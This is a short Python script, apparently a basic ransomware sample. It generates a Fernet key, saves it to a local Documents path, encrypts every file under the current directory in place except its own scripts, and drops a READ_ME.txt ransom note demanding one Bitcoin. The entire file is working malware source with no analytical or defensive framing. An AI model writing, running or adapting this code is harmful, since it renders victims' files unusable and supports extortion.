from cryptography.fernet import Fernet
import os

def generate_key(): 
    key = Fernet.generate_key()
    with open('C:/Users/pc/Documents/key.key', 'wb') as f:
        f.write(key)

def load_key():
    return open('C:/Users/pc/Documents/key.key', 'rb').read()

def encrypt_file(file, key):
    f = Fernet(key)
    with open(file, 'rb') as fe:
        data = fe.read()    
    data_encrypted = f.encrypt(data)
    with open(file, 'wb') as fe:
        fe.write(data_encrypted)

def find_dir(directory):
    dir = []
    for r, _, f in os.walk(directory):   
        for n in f:
            p = os.path.join(r,n)
            if n != 'ransomware.py' and n != 'decrypt.py':
                dir.append(p)
    return dir

def create_readme():
    with open('READ_ME.txt', 'w') as r:
        r.write('You were hacked and all your files were encrypted\n')
        r.write('Send 1 Bitcoin to the wallet XXXX and send a receipt..\n')
        r.write('Otherwise, we will keep the key with us.\n')

def main():
    generate_key()
    key = load_key()
    cd = os.getcwd()
    dc = find_dir(cd)

    for f in dc:
        encrypt_file(f, load_key())
    
    create_readme()
    print(f'All files from {cd} were crypted')

if __name__=='__main__':
    main()